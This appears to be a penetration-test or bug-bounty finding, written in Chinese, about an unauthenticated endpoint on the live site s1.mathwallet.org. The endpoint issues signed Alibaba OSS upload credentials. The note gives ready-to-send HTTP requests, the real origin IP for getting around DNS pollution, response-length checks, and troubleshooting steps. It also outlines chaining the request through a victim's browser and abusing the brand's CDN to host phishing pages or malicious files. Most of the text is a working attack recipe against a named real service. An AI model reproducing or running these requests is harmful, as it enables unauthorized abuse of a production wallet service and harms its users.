# s1.mathwallet.org getOssUploadPolicy —— 零自定义头的 PATH_INFO 形态（浏览器/跨站简单请求可直达）

## 0. 一句话
s1 的 PHP 后端同时吃两种路由：`/index.php/<module>/<action>/<x>.php`（PATH_INFO）与 `/index.php` + `X-Rewrite-URL`。
PATH_INFO 形态**不需要任何自定义请求头**，空 body 即返回逐请求现签的阿里云 OSS 直传凭据（`jsupload/` 前缀）。
本条的重点不是凭据本身（与 857 / 752 是同一套 jsupload 桶面），而是：
1）它是浏览器可发起的「简单请求」形态（无预检），可作为受害者浏览器侧链路入口；
2）可用「不存在动作」的 152B 固定错误体做负控，排除框架兜底 200 造成的未授权误报。

## 1. 前置条件
- `s1.mathwallet.org` 可达。真实 A 记录 `47.251.10.66`（nginx/1.16.1 + PHP/7.4.0）。
- 本环境 DNS 会返回污染 IPv6 `2001::9df0:c05`：走平台 HTTP 代理，或 `--resolve` 到真实 IP 并保留 `Host`/SNI。
- 无需账号 / Cookie / PHPSESSID / Token / 签名 / 任何自定义请求头。
  `Content-Type: text/plain` 只是为了让 curl 不要带默认的 urlencoded 头，不是服务端要求。

## 2. 请求与回显

### 2.1 PATH_INFO 形态（本条重点）
```
POST /index.php/apiTools/getOssUploadPolicy/zzq.php HTTP/2
Host: s1.mathwallet.org
Content-Type: text/plain
Content-Length: 0
```
```
HTTP/2 200
content-length: 728
X-Powered-By: PHP/7.4.0
Set-Cookie: PHPSESSID=<匿名新建>

{"serviceProvider":"ali-oss",
 "accessid":"LTAI5tL2<REDACTED>",
 "host":"https://oss-us-cdn.maiziqianbao.net/",
 "policy":"<base64>",
 "signature":"<base64 24B>",
 "expire":<unix ts>,
 "callback":"<base64>",
 "dir":"jsupload/"}
```
路径里的 `zzq.php` 只是占位，任意 `<x>.php` 均可（PATH_INFO 被忽略）。

policy 解码：
```json
{"expiration":"2026-11-12T03:41:08Z",
 "conditions":[["content-length-range",0,2097152],
               ["starts-with","$key","jsupload/"]]}
```
callback 解码：
```json
{"callbackUrl":"https://api.maiziqianbao.net/apiTools/ossUploadCallback", ...}
```

### 2.2 X-Rewrite-URL 形态（等价，细节见 857）
```
POST /index.php HTTP/2
Host: s1.mathwallet.org
X-Rewrite-URL: /apiTools/getOssUploadPolicy
Content-Type: text/plain
Content-Length: 0
```
```
HTTP/2 200, content-length: 728
expire=<另一个 ts>, signature=<另一串 base64>
```
两次（2.1 与 2.2）响应体只差 31 字节（expire + signature），⇒ **逐请求现签，不是缓存**。

### 2.3 负控：不存在的动作
```
POST /index.php/apiTools/zzqNoSuchAction43571/zzq.php HTTP/2
Host: s1.mathwallet.org
Content-Type: text/plain
Content-Length: 0
```
```
HTTP/2 200, content-length: 152
{"success":false,"data":{"errCode":0},
 "message":"系统无法找到请求的 \"zzqNoSuchAction43571\" 动作."}
```
152B vs 728B 不同构 ⇒ 728B 的策略体是真实动作签发，不是框架/网关兜底响应。

## 3. 判据（三条齐了才定性）
1. HTTP 200 + `content-length: 728/729` + `X-Powered-By: PHP/7.4.0` + body 是 JSON（不是 HTML 回落页）。
2. 字段齐：`serviceProvider=ali-oss`，且同时存在 `accessid` / `policy` / `signature` / `expire` / `callback` / `dir=jsupload/`。
3. 两个 base64 都能解且自洽：policy 里 `starts-with $key jsupload/` + `content-length-range 0..2097152`；callback 里 `callbackUrl` 指向域外业务回调主机。

长度速查（现场判分支最快）：

| Content-Length | 含义 |
|---|---|
| 728 / 729 + ali-oss | 本条：jsupload 公开上传凭据 |
| 152 | 动作不存在（负控，证明不是兜底） |
| 93 | 路由头被剥 / 打到另一实例（X-Rewrite-URL 形态常见） |
| 775 + aws-s3 | cloud 侧 KYC / AWS 分支（见 752 / 857） |

## 4. 为什么单独记这一条：零自定义头 ⇒ 可达性不同
- PATH_INFO 形态是「简单请求」：`<form method=post enctype=text/plain>`、`fetch(url,{method:'POST',mode:'no-cors'})`、
  甚至 `<img>`/`<script>` 之类都无需 CORS 预检，就能把这个请求打到 s1。
- 因此它可以接进「由受害者浏览器发起」的链路（例如配合 s1 上的反射注入页 1357 / 860 做同源 fetch），
  拿到的是**受害者出口 IP 视角**的签发，而不是攻击机视角（出口相关分支/风控场景有意义）。
- **边界**：跨站读取响应仍受 SOP/CORS 限制；本条的实锤只是「请求可零自定义头发起并拿到策略」，
  不要声称「跨站可读凭据」。签名有效期约 8h，且 policy 把写入锁在 `jsupload/` 前缀、单对象 ≤2MB。
- 152B 负控是方法论层面的价值：很多「未授权」误报来自框架兜底 200，先打一个不存在的动作看是否同构。

## 5. 影响与授权边界
- **实锤**：匿名者可零成本反复领取「向 `oss-us-cdn.maiziqianbao.net` 的 `jsupload/` 前缀写任意文件名、≤2MB 对象」的策略，
  即品牌 CDN 域名下的内容分发滥用（钓鱼页/恶意文件/诱饵图）。
- **未实测**：桶与回调主机 `api.maiziqianbao.net` 均在授权主域之外，本轮只领策略 + 本地解码，未上传、未触回调；
  写入与回调副作用属「潜在」。若获该域书面授权再闭环，最小化做法：单个 1 字节对象，用完即删，mimeType/filename 用无害值。
- 本分支与 KYC 私桶无关，KYC 私桶凭据见 857。

## 6. 常见失败原因
- 152B → 动作名拼错（`getOssUploadPolicy` 驼峰大小写敏感），或 module 写错（`apiTools`）。
- 93B → 用的是 X-Rewrite-URL 形态且头被中间层剥掉；改用 PATH_INFO 形态。
- 返回 HTML 大页 → 打到前端站点或 CDN 回落页；核对 `Server` / `X-Powered-By`。
- 连接超时 / 打到 `2001::` 地址 → DNS 污染，改走平台代理或 `--resolve` 到 47.251.10.66。
- 两次请求字节完全相同 → 命中缓存；拉开时间再取，`signature`/`expire` 必须变化。
- 拿到 775B / aws-s3 → 打到了 cloud 侧后端，或 URL 上带了 `flag=kyc`（见 857 / 752）。
- 解码报 `binascii.Error: Incorrect padding` → 取到的是 HTML 而不是 JSON（或 `+`/`/` 在传输中被改写）。

## 7. 与既有条目的关系
- **857 §2.3**：同一个 s1 主机上完全相同的 jsupload 凭据，但用 `X-Rewrite-URL` 形态；本条补的是
  **PATH_INFO、零自定义头**这条形态 + 152B 无动作负控。
- **752 §10**：cloud.mathwallet.org 上的同分支策略（另一入口 / 另一主机）。
- **826**：s1 `/apiTwitter/*` 网关 + X-Rewrite-URL 绕过，泛化到领取 AWS S3 / 阿里 OSS 凭据。
- **849 / 854 / 1357 / 860 / 1250**：s1 PATH_INFO 路由形态的其他用法（反射注入、开放重定向、同源 fetch、404 回显）。
- 结论：打 s1 时**先把两种路由形态都试一遍**，一种 93B 另一种可能 728B。